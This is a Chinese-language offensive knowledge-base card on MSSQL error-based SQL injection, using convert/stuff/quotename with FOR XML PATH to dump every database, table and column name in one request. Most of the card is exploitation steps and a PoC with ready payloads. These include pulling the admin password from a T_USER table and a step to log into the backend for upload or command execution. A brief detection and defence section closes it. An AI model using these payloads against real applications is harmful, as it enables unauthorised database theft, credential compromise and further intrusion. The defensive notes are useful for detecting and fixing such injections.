---
id: web-generic-sqli-mssql-error-stuff-quotename-batch-dump
title: MSSQL 报错注入一条语句批量拖库：convert(int, stuff((select quotename(...) ... for xml path('')),1,0,'')) 把整个结果集塞进错误信息
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-error-stuff-quotename-batch-dump
tags:
- sqli
- mssql
- error-based
- quotename
- for-xml-path
- stuff
- implicit-cast
- data-exfiltration
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V908
  verified_at: '2026-11-17T15:18:11+08:00'
  notes: 已对照原文与全部25张图核对：图10/11 为 convert(int,stuff((select quotename(name) from sys.databases/sys.objects ... for xml path('')),1,0,'')) 的响应，错误页回显 '[master][tempdb][model][msdb]...' 拼接库名（图15 亦含 ReportServer），图11 表名 [T_GROUP][T_SMS][T_USER] 等与 payload 均在 HackBar 中可见；闭合方式 ') and 1=...--+、非 sa 权限（图14 拒绝 xp_cmdshell）、quotename+for xml path('')+stuff 一次性批量枚举与原文一致。dedup：与 error-based-extraction（通用报错总览）、noecho-bulkinsert-readback（FOR XML PATH 仅用于回读命令输出）为同通道不同能力，dedup_review 成立，非重复。未验证点：PoC 未执行；原文无受影响版本，未设 versions；图10 错误串被模糊化，卡内示例错误信息为合理示意。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-error-stuff-quotename-batch-dump/
draft: false
kb_aliases:
- MSSQL 快速报错注入
- quotename for xml path 批量回显
- convert(int,stuff(...)) 报错注入
- 一条语句查全部库名
- 报错注入批量列表/列/数据
- 类型转换错误拖动整库
---

## 一句话结论

在会回显数据库错误的 MSSQL 注入点，把 `convert(int, stuff((select quotename(name) from sys.databases for xml path('')),1,0,''))` 作为条件表达式插入，`FOR XML PATH('')` 会把查询结果的**所有行拼成一个字符串**，再与 int 比较触发隐式转换失败，整库名的拼接串一次性出现在错误信息里；把 `sys.databases` 换成目标库的 `sys.objects`/`sys.columns` 或业务表字段，即可用同样的单条请求批量拖出表名、列名和字段值，速度接近联合查询，比逐条 union/盲注快得多。

## 原理

- **报错通道**：SQL Server 在 `nvarchar` 与 `int` 比较/赋值时做隐式转换，失败会报「在将 nvarchar 值 '<原值>' 转换成数据类型 int 时失败」，错误信息包含整段字符串；ASP.NET 等应用把详细错误页直接返回时，这就是数据外带通道。
- **多行拼一行**：`SELECT ... FOR XML PATH('')` 是 T-SQL 把结果集序列化为 XML 的写法；`PATH('')` 去掉行标签后，多行值直接拼接为一个字符串（列别名控制标签，可用 `name AS [text()]` 或 `''` 列名避免标签）。
- **`quotename` 的作用**：`QUOTENAME(name)` 给每个标识符加 `[]`（或 `""`），既让拼接结果里各名字边界清晰、可直接复制回 SQL 使用，也避免名字中的特殊字符干扰。
- **`stuff(...,1,0,'')` 的作用**：`STUFF(串, 1, 0, '')` 表示从第 1 位开始删除 0 个字符并插入空串，结果与原串相同，在这里是恒等包装（可绕过部分基于函数名的规则或套用惯用模板）。常见等价写法是 `stuff((select ','+name ... for xml path('')),1,1,'')`——从第 1 位删掉 1 个字符，用来去掉首个分隔符。
- **为什么能一次性枚举**：`sys.databases`（库）、`<库>.sys.objects where type='U'`（用户表）、`<库>.sys.columns where object_id=object_id('<表>')`（列）都是可直接查询的目录视图，`FOR XML PATH('')` 把全表结果合并后只触发一次错误，等于一次请求取回一整批名字。
- **数据取值同理**：`convert(int,stuff((select quotename(UserPwd) from T_USER where USNM='admin' for xml path('')),1,0,''))` 直接把目标字段值带进错误页。

## 触发条件

- 注入点后端为 Microsoft SQL Server，且应用返回详细数据库错误（非统一 500 页）。
- 当前数据库账号对目标目录视图/表有 SELECT 权限（普通用户通常可读 `sys.databases` 的可见部分与有权限的 `sys.objects`/`sys.columns`，无需 sa）。
- 注入位置可拼接任意表达式（`and`/`or` 条件或字符串内置）。
- 结果串长度受错误信息/类型转换的长度上限约束，超长时可分段或按库/表逐个查询。

## 利用步骤

1. 确认报错回显与注入闭合（如 `') and 1=1 --+` 正常、`') and 1=convert(int,@@version)--+` 回显版本）。
2. 一次列出所有可见数据库名：
   ```sql
   ') and 1=convert(int,stuff((select quotename(name) from sys.databases for xml path('')),1,0,''))--+
   ```
   错误页出现 `[master][tempdb][目标库]...`。
3. 列出指定库的用户表：
   ```sql
   ') and 1=convert(int,stuff((select quotename(name) from 目标库.sys.objects where type='U' for xml path('')),1,0,''))--+
   ```
4. 列出指定表的列：
   ```sql
   ') and 1=convert(int,stuff((select quotename(name) from 目标库.sys.columns where object_id=object_id('表名') for xml path('')),1,0,''))--+
   ```
5. 取字段值（先查用户名再按条件查口令）：
   ```sql
   ') and 1=convert(int,stuff((select quotename(USNM) from 表 for xml path('')),1,0,''))--+
   ') and 1=convert(int,stuff((select quotename(PSWD) from T_USER where USNM='admin' for xml path('')),1,0,''))--+
   ```
6. 拿到后台口令后登录后台继续利用（上传/命令执行等）。若目标口令为加盐 MD5 无法离线破解，可继续用同一语句枚举其它表或转向其它系统。

## PoC

```text
# 闭合原查询后，一条请求列出全部库名
Users/xx.ashx?ID=00') and 1=convert(int,stuff((select quotename(name) from sys.databases for xml path('')),1,0,''))--+

# 错误页回显形如：
#   在将 nvarchar 值 '[master][tempdb][LMSmini][ReportServer]...' 转换成数据类型 int 时失败。

# 表 / 列 / 数据
') and 1=convert(int,stuff((select quotename(name) from 库名.sys.objects where type='U' for xml path('')),1,0,''))--+
') and 1=convert(int,stuff((select quotename(name) from 库名.sys.columns where object_id=object_id('表名') for xml path('')),1,0,''))--+
') and 1=convert(int,stuff((select quotename(PSWD) from T_USER where USNM='admin' for xml path('')),1,0,''))--+
```

说明：以上 payload 需按注入点闭合方式（单引号/括号）调整；本会话未执行。

## 变体与关联

- **分隔符变体**：`stuff((select ','+name from ... for xml path('')),1,1,'')` 用逗号分隔并去掉首字符，结果更易切分；`+char(10)` 可换行。
- **列别名控制**：`select name as [text()] ... for xml path('')` 或 `select ''+name ...` 去掉每个值的 XML 标签。
- **多列合并**：`select quotename(name)+':'+quotename(type) from ...` 一次带出两个字段。
- **同通道其它函数**：`convert(int,@@version)`、`convert(int,db_name())` 验证通道；`cast(... as int)` 等价。
- **与盲注/无回显回读的区别**：本卡依赖详细错误页一次性批量回显；若错误页被统一（无回显），需改用时间盲注或 `BULK INSERT` 回读（见关联卡）。
- 关联：[[web-generic-sqli-error-based-extraction]]、[[web-generic-sqli-mssql-noecho-command-output-bulkinsert-readback]]、[[web-generic-sqli-mssql-having-group-by-length-limit-100]]。

## 检测与防御

- **检测**：请求参数中出现 `convert(`/`cast(` 与 `for xml path`、`quotename`、`sys.databases`/`sys.objects`/`sys.columns`、`stuff(` 的组合；响应中频繁出现「在将 nvarchar 值 ... 转换成数据类型 int 时失败」等数据库原文错误；短时间内同一参数被大量结构化查询。
- **防御**：全部 SQL 参数化（存储过程/预编译），消除拼接注入；生产环境关闭详细错误（customErrors/统一错误页、`web.config` 关闭 `mode=Off`），错误只进内部日志；数据库账号最小权限（去掉 sysadmin/db_owner，按业务授权）；开启 SQL Server 审核并对异常目录视图查询告警；WAF 仅作补充。
